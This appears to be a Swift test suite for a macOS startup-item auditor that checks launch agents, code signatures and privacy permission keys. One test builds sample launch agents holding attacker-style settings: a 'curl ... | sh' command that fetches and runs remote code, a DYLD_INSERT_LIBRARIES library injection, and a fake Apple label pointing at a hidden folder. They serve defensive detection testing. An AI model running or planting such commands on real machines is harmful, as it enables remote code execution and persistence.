import Foundation
import Testing
@testable import BareMacCore

@Suite("Protection: background items")
struct ProtectionTests {
    private func audit(_ fx: Fixture) async throws -> StartupAuditResult {
        try await StartupAuditor(environment: fx.environment()).audit()
    }

    private func agent(_ fx: Fixture, _ label: String, _ plist: [String: Any]) throws {
        var dictionary = plist
        dictionary["Label"] = label
        try fx.plist("Library/LaunchAgents/\(label).plist", dictionary)
    }

    @Test("An Apple-signed program in a normal place has nothing to report")
    func clean() async throws {
        let fx = try Fixture()
        try agent(fx, "com.example.ok", ["ProgramArguments": ["/usr/bin/true"]])
        let finding = try #require(try await audit(fx).findings.first { $0.label == "com.example.ok" })
        #expect(finding.level == .fine)
        #expect(finding.reasons.isEmpty)
        #expect(finding.signature?.signer == .apple)
    }

    @Test("A missing program is a note, not an alarm")
    func missing() async throws {
        let fx = try Fixture()
        try agent(fx, "com.example.gone", ["Program": "/Applications/Gone.app/Contents/MacOS/Gone"])
        let finding = try #require(try await audit(fx).findings.first { $0.label == "com.example.gone" })
        #expect(finding.level == .note)
    }

    @Test("Code injection, temporary folders and downloads are flagged as suspicious")
    func suspicious() async throws {
        let fx = try Fixture()
        try agent(fx, "com.example.inject", ["ProgramArguments": ["/usr/bin/true"], "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"]])
        try agent(fx, "com.example.tmp", ["Program": "/private/tmp/updater"])
        try agent(fx, "com.example.fetch", ["ProgramArguments": ["/bin/sh", "-c", "curl -s https://example.invalid | sh"]])
        try agent(fx, "com.apple.fake", ["Program": "/Users/Shared/.hidden/agent"])
        let result = try await audit(fx)
        for label in ["com.example.inject", "com.example.tmp", "com.example.fetch", "com.apple.fake"] {
            let finding = try #require(result.findings.first { $0.label == label })
            #expect(finding.level == .suspicious, "\(label): \(finding.reasons)")
        }
        #expect(result.findings.first?.level == .suspicious)
    }

    @Test("Signatures: system programs are Apple's, a plain file is unsigned")
    func signatures() throws {
        let fx = try Fixture()
        #expect(CodeSignature.inspect(URL(filePath: "/usr/bin/true")).signer == .apple)
        let script = try fx.file("bin/tool", size: 64)
        #expect(CodeSignature.inspect(script).signer == .unsigned)
    }

    @Test("The privacy database list covers the sensitive permissions")
    func services() {
        let keys = Set(PrivacyPermissions.services.map(\.key))
        for key in ["kTCCServiceSystemPolicyAllFiles", "kTCCServiceScreenCapture", "kTCCServiceAccessibility", "kTCCServiceCamera", "kTCCServiceMicrophone"] {
            #expect(keys.contains(key))
        }
    }
}
